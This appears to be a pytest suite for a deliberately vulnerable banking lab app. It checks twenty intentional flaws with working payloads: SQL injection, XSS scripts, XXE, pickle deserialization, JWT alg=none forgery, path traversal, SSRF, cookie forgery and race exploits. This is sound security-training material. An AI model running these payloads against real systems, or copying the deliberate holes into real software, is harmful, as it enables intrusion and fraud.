"""
ROCK Bank regression and vulnerability-verification suite.

Run with:  python -m pytest -v tests/test_rockbank.py
Uses an isolated temporary working directory per test, never the workspace DB.
"""
import io
import os
import sys
import json
import time
import base64
import pickle
import shutil
import sqlite3
import tempfile
import threading
import importlib
from contextlib import closing
from pathlib import Path

import jwt
import pytest
import requests
from werkzeug.serving import make_server

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))


@pytest.fixture
def client(monkeypatch):
    """Fresh app + fresh disposable DB/files in an isolated temp dir for every test."""
    orig_cwd = os.getcwd()
    test_dir = tempfile.mkdtemp(prefix="rockbank_pytest_")
    monkeypatch.chdir(test_dir)
    import app as rockbank_app
    importlib.reload(rockbank_app)  # re-run module-level ensure_schema_and_seed() in this cwd
    rockbank_app.app.config["TESTING"] = True
    try:
        with rockbank_app.app.test_client() as c:
            yield c, rockbank_app
    finally:
        try:
            monkeypatch.chdir(orig_cwd)
        except Exception:
            os.chdir(orig_cwd)
        shutil.rmtree(test_dir, ignore_errors=True)


def login(client, username, password, referer=None):
    headers = {"Referer": referer} if referer else {}
    return client.post("/login", data={"username": username, "password": password}, headers=headers)


class _LocalTestServer:
    """Ephemeral localhost threaded WSGI server for controlled SSRF & concurrency tests."""

    def __init__(self, wsgi_app):
        self.server = make_server("127.0.0.1", 0, wsgi_app, threaded=True)
        self.port = self.server.server_port
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)

    def __enter__(self):
        self.thread.start()
        return f"http://127.0.0.1:{self.port}"

    def __exit__(self, exc_type, exc, tb):
        self.server.shutdown()
        self.thread.join(timeout=3)


# ---------------------------------------------------------------- startup / schema
def test_app_starts_and_creates_schema(client):
    c, app = client
    assert os.path.exists(os.path.join(os.getcwd(), app.DB))


def test_seed_users_exist_on_first_boot(client):
    c, app = client
    with closing(sqlite3.connect(app.DB)) as conn:
        n = conn.execute("SELECT COUNT(*) FROM users").fetchone()[0]
    assert n == 3  # admin, arjun.mehta, neha.kapoor


# ---------------------------------------------------------------- persistence
def test_database_persists_across_reimport_without_reset(client):
    """
    Simulates an app restart: call ensure_schema_and_seed() again and confirm
    existing data is NOT wiped, only missing pieces are backfilled.
    """
    c, app = client
    with closing(sqlite3.connect(app.DB)) as conn:
        conn.execute(
            "INSERT INTO users(username,password_hash,role,display_name) "
            "VALUES ('restart_check','x','customer','Restart Check')"
        )
        conn.commit()
        before = conn.execute("SELECT COUNT(*) FROM users").fetchone()[0]

    app.ensure_schema_and_seed()

    with closing(sqlite3.connect(app.DB)) as conn2:
        after = conn2.execute("SELECT COUNT(*) FROM users").fetchone()[0]
        exists = conn2.execute("SELECT 1 FROM users WHERE username='restart_check'").fetchone()
    assert after == before, "ensure_schema_and_seed() must not delete existing rows"
    assert exists is not None


def test_explicit_reset_does_wipe(client):
    c, app = client
    with closing(sqlite3.connect(app.DB)) as conn:
        conn.execute(
            "INSERT INTO users(username,password_hash,role,display_name) "
            "VALUES ('will_be_wiped','x','customer','x')"
        )
        conn.commit()

    app.reset_everything()

    with closing(sqlite3.connect(app.DB)) as conn2:
        wiped = conn2.execute("SELECT 1 FROM users WHERE username='will_be_wiped'").fetchone()
        count = conn2.execute("SELECT COUNT(*) FROM users").fetchone()[0]
    assert wiped is None
    assert count == 3  # back to seed state


# ---------------------------------------------------------------- core banking workflows & stability
def test_registration_and_login(client):
    c, app = client
    r = c.post("/register", data={"username": "new_customer", "password": "longpassword1"})
    assert r.status_code == 302
    r = login(c, "new_customer", "longpassword1")
    assert r.status_code == 302 and r.headers["Location"] == "/dashboard"


@pytest.mark.parametrize("page", [
    "/dashboard", "/accounts", "/transfers", "/transactions", "/statements",
    "/cards", "/profile", "/support", "/notifications", "/loans",
])
def test_banking_pages_load_when_logged_in(client, page):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    r = c.get(page)
    assert r.status_code == 200


def test_missing_account_returns_404_not_500(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    r = c.get("/accounts/99999")
    assert r.status_code == 404
    assert b"Account not found" in r.data


def test_cards_displays_logged_in_users_card_suffix(client):
    c, app = client
    login(c, "neha.kapoor", "Password@456")
    r = c.get("/cards")
    assert r.status_code == 200
    assert b"7788" in r.data


def test_forged_cookie_for_unknown_user_redirects_cleanly(client):
    c, app = client
    forged = base64.b64encode(b"ghost_user:customer").decode()
    c.set_cookie("session", forged)
    r = c.get("/dashboard")
    assert r.status_code == 302 and r.headers["Location"].endswith("/login")


def test_transfer_between_real_accounts(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    r = c.post("/transfers", data={"to_account_number": "XXXX-XXXX-7788", "amount": "10"})
    assert b"Transfer complete" in r.data


def test_statement_download(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    r = c.get("/statements/download?file=jan_2026.txt")
    assert r.status_code == 200 and b"ROCK Bank e-Statement" in r.data


def test_card_dispute_normal_upload(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    r = c.post("/cards", data={"proof": (io.BytesIO(b"evidence"), "receipt.png")}, content_type="multipart/form-data")
    assert b"Dispute filed" in r.data


def test_support_ticket_normal_text(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    c.post("/support", data={"subject": "Question", "body": "Plain text, no markup."})
    r = c.get("/support")
    assert b"Plain text, no markup." in r.data


def test_notifications_normal_roundtrip(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    c.post("/notifications", data={"email": "on"})
    r = c.get("/notifications")
    assert b"email" in r.data


# ================================================================ the 20 objectives

def test_01_sql_injection(client):
    c, app = client
    r = c.post("/login", data={"username": "admin' --", "password": "anything"})
    assert r.status_code == 302
    all_cookies = " ".join(r.headers.getlist("Set-Cookie"))
    assert app.FLAGS["sql_injection"] in all_cookies


def test_02_idor(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    r = c.get("/accounts/3")  # neha's account
    html = r.data.decode()
    assert "Neha Kapoor" in html
    assert app.FLAGS["idor"] in html


def test_03_broken_access_control(client):
    c, app = client
    r = c.get("/admin/audit-log")  # unauthenticated
    html = r.data.decode()
    assert "arjun.mehta" in html
    assert app.FLAGS["broken_access_control"] in html


def test_04_privilege_escalation(client):
    c, app = client
    r = c.post("/onboard/a91f7e2c", data={"username": "escalate1", "password": "longpassword1", "role": "admin"})
    assert app.FLAGS["privilege_escalation"] in r.data.decode()
    with closing(sqlite3.connect(app.DB)) as conn:
        role = conn.execute("SELECT role FROM users WHERE username='escalate1'").fetchone()[0]
    assert role == "admin"


def test_05_stored_xss(client):
    """
    Verifies unescaped server-side storage & rendering of markup in /support and /admin
    plus flag emission. Note: Flask's test client does not execute browser JavaScript.
    """
    c, app = client
    payload = "<script>alert(1)</script>"
    login(c, "arjun.mehta", "Password@123")
    c.post("/support", data={"subject": "x", "body": payload})
    support_html = c.get("/support").data.decode()
    assert payload in support_html, "payload must be rendered unescaped in /support DOM"

    admin_jar_client = app.app.test_client()
    login(admin_jar_client, "admin", "Adm1n@2024", referer="http://localhost/login")
    admin_html = admin_jar_client.get("/admin").data.decode()
    assert payload in admin_html, "payload must be rendered unescaped in /admin DOM"
    assert app.FLAGS["stored_xss"] in admin_html


def test_06_reflected_xss(client):
    """
    Verifies unescaped reflection of query parameter `q` in /transactions HTML plus flag.
    Note: Flask's test client does not execute browser JavaScript.
    """
    c, app = client
    payload = "<script>x</script>"
    login(c, "arjun.mehta", "Password@123")
    r = c.get(f"/transactions?q={payload}")
    html = r.data.decode()
    assert f"Showing results for: {payload}" in html
    assert app.FLAGS["reflected_xss"] in html


def test_07_csrf(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    with closing(sqlite3.connect(app.DB)) as conn:
        before_neha = conn.execute("SELECT balance FROM accounts WHERE id=3").fetchone()[0]
    # Simulate cross-origin submission without Referer header
    r = c.post(
        "/transfers",
        data={"to_account_number": "XXXX-XXXX-7788", "amount": "5"},
        headers={"Origin": "https://evil.example"},
    )
    with closing(sqlite3.connect(app.DB)) as conn:
        after_neha = conn.execute("SELECT balance FROM accounts WHERE id=3").fetchone()[0]
    assert after_neha == before_neha + 5
    assert app.FLAGS["csrf"] in r.data.decode()


def test_08_ssrf(client):
    """
    Spins up an isolated localhost HTTP server for the app itself and forces
    POST /loans to fetch /internal/credit-feed over real TCP, proving SSRF flag leak.
    """
    c, app = client
    with _LocalTestServer(app.app) as base_url:
        sess = requests.Session()
        sess.post(f"{base_url}/login", data={"username": "arjun.mehta", "password": "Password@123"}, timeout=5)
        r = sess.post(f"{base_url}/loans", data={"bureau_url": f"{base_url}/internal/credit-feed"}, timeout=5)
        assert r.status_code == 200
        assert app.FLAGS["ssrf"] in r.text


def test_09_path_traversal(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    r = c.get("/statements/download?file=../secrets_store/statement_archive.txt")
    assert r.status_code == 200
    assert app.FLAGS["path_traversal"] in r.data.decode()


def test_10_weak_auth(client):
    c, app = client
    r = c.get("/legacy/users-export")
    text = r.data.decode()
    assert app.FLAGS["weak_auth"] in text
    # Verify unsalted MD5 hash for arjun.mehta ("Password@123") is exposed
    assert app.md5("Password@123") in text


def test_11_session_mgmt_forged_cookie(client):
    c, app = client
    forged = base64.b64encode(b"admin:admin").decode()
    c.set_cookie("session", forged)
    r = c.get("/admin")
    assert r.status_code == 200
    assert app.FLAGS["session_mgmt"] in r.data.decode()


def test_11b_session_mgmt_real_login_not_falsely_flagged(client):
    c, app = client
    login(c, "admin", "Adm1n@2024", referer="http://localhost/login")
    r = c.get("/admin")
    assert r.status_code == 200
    assert app.FLAGS["session_mgmt"] not in r.data.decode()


def test_12_jwt_weakness(client):
    c, app = client
    # 1. Start as a normal low-privilege customer
    r_tok = c.post("/api/mobile/token", data={"username": "arjun.mehta", "password": "Password@123"})
    assert r_tok.status_code == 200
    cust_token = r_tok.get_json()["token"]

    # 2. Exploit alg=none bypass without knowing any secret
    def b64u(obj):
        return base64.urlsafe_b64encode(json.dumps(obj).encode()).rstrip(b"=").decode()

    forged_none = f"{b64u({'alg': 'none', 'typ': 'JWT'})}.{b64u({'username': 'arjun.mehta', 'role': 'admin'})}."
    r_none = c.get("/api/mobile/me", headers={"Authorization": f"Bearer {forged_none}"})
    assert r_none.status_code == 200
    assert app.FLAGS["jwt_weakness"] in r_none.data.decode()

    # 3. Exploit weak HMAC secret ("rb_m0bile_2024") to re-sign escalated claims
    decoded = jwt.decode(cust_token, app.JWT_SECRET, algorithms=["HS256"])
    assert decoded["role"] == "customer"
    forged_hs256 = jwt.encode({"username": "arjun.mehta", "role": "admin"}, "rb_m0bile_2024", algorithm="HS256")
    r_hs = c.get("/api/mobile/me", headers={"Authorization": f"Bearer {forged_hs256}"})
    assert r_hs.status_code == 200
    assert app.FLAGS["jwt_weakness"] in r_hs.data.decode()


def test_13_mass_assignment(client):
    c, app = client
    c.post("/register", data={"username": "ma_tester", "password": "longpassword1", "is_premium": "1", "daily_limit": "999999"})
    login(c, "ma_tester", "longpassword1")
    r = c.get("/profile")
    html = r.data.decode()
    assert "999999" in html
    assert app.FLAGS["mass_assignment"] in html


def test_14_insecure_upload(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    # Traversal upload escaping UPLOAD_DIR into current test temp dir (cleaned up by fixture)
    r = c.post("/cards", data={"proof": (io.BytesIO(b"x"), "../escaped_test_upload.txt")}, content_type="multipart/form-data")
    assert app.FLAGS["insecure_upload"] in r.data.decode()
    assert os.path.exists(os.path.join(os.getcwd(), "escaped_test_upload.txt"))

    # Arbitrary extension upload (.html) served directly from /uploads/
    c.post("/cards", data={"proof": (io.BytesIO(b"<h1>uploaded</h1>"), "dispute_note.html")}, content_type="multipart/form-data")
    r_served = c.get("/uploads/dispute_note.html")
    assert r_served.status_code == 200 and b"<h1>uploaded</h1>" in r_served.data


def test_15_race_condition_concurrent(client):
    """
    Fires two truly concurrent POST /redeem-cashback requests over localhost TCP
    using a threading.Barrier to exploit the 0.4s TOCTOU window.
    """
    c, app = client
    with closing(sqlite3.connect(app.DB)) as conn:
        start_bal = conn.execute("SELECT balance FROM accounts WHERE id=3").fetchone()[0]

    with _LocalTestServer(app.app) as base_url:
        s1 = requests.Session()
        s2 = requests.Session()
        s1.post(f"{base_url}/login", data={"username": "neha.kapoor", "password": "Password@456"}, timeout=5)
        s2.cookies.update(s1.cookies)

        barrier = threading.Barrier(2)
        results = []

        def worker(sess):
            barrier.wait(timeout=5)
            resp = sess.post(f"{base_url}/redeem-cashback", allow_redirects=False, timeout=5)
            results.append(resp)

        t1 = threading.Thread(target=worker, args=(s1,))
        t2 = threading.Thread(target=worker, args=(s2,))
        t1.start(); t2.start()
        t1.join(timeout=10); t2.join(timeout=10)

    with closing(sqlite3.connect(app.DB)) as conn:
        redeem_count = conn.execute("SELECT COUNT(*) FROM redeemed WHERE user_id=3 AND code='WELCOME100'").fetchone()[0]
        end_bal = conn.execute("SELECT balance FROM accounts WHERE id=3").fetchone()[0]

    assert redeem_count >= 2, f"expected race condition duplicate rows, got {redeem_count}"
    assert end_bal >= start_bal + 200
    all_audit_cookies = " ".join(r.cookies.get("x_audit_note", "") for r in results)
    assert app.FLAGS["race_condition"] in all_audit_cookies


def test_16_rate_limiting(client):
    c, app = client
    for _ in range(11):
        c.post("/login", data={"username": "rl_tester", "password": "wrong"})
    r = c.post("/login", data={"username": "rl_tester", "password": "wrong"})
    assert app.FLAGS["rate_limiting"] in r.data.decode()


def test_17_open_redirect(client):
    c, app = client
    r = c.post("/login?next=https://evil.example.com", data={"username": "arjun.mehta", "password": "Password@123"})
    assert r.status_code == 302
    assert r.headers["Location"] == "https://evil.example.com"
    assert app.FLAGS["open_redirect"] in r.headers.get("X-Redirect-Audit", "")


def test_18_xxe(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    xxe_uri = (Path(os.getcwd()) / "secrets_store" / "xxe_only.txt").resolve().as_uri()
    payload = f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{xxe_uri}">]><foo>&xxe;</foo>'
    r = c.post("/statements/import", data={"xml": payload})
    assert app.FLAGS["xxe"] in r.data.decode()


def test_19_insecure_deserialization(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")

    class Evil:
        def __reduce__(self):
            return (str, ("deserialized_via_reduce",))

    blob = base64.b64encode(pickle.dumps(Evil())).decode()
    c.set_cookie("notif_prefs", blob)
    r = c.get("/notifications")
    html = r.data.decode()
    assert "deserialized_via_reduce" in html
    assert app.FLAGS["insecure_deserialization"] in html


def test_20_business_logic_info_exposure(client):
    c, app = client
    login(c, "arjun.mehta", "Password@123")
    with closing(sqlite3.connect(app.DB)) as conn:
        arjun_before = conn.execute("SELECT balance FROM accounts WHERE id=2").fetchone()[0]
        neha_before = conn.execute("SELECT balance FROM accounts WHERE id=3").fetchone()[0]

    r = c.post("/transfers", data={"to_account_number": "XXXX-XXXX-7788", "amount": "-50"})
    with closing(sqlite3.connect(app.DB)) as conn:
        arjun_after = conn.execute("SELECT balance FROM accounts WHERE id=2").fetchone()[0]
        neha_after = conn.execute("SELECT balance FROM accounts WHERE id=3").fetchone()[0]

    assert arjun_after == arjun_before + 50, "negative transfer must credit sender"
    assert neha_after == neha_before - 50, "negative transfer must debit recipient"
    assert app.FLAGS["business_logic_info_exposure"] in r.data.decode()

    r2 = c.get("/legacy/users-export")
    assert app.FLAGS["business_logic_info_exposure"] in r2.data.decode()
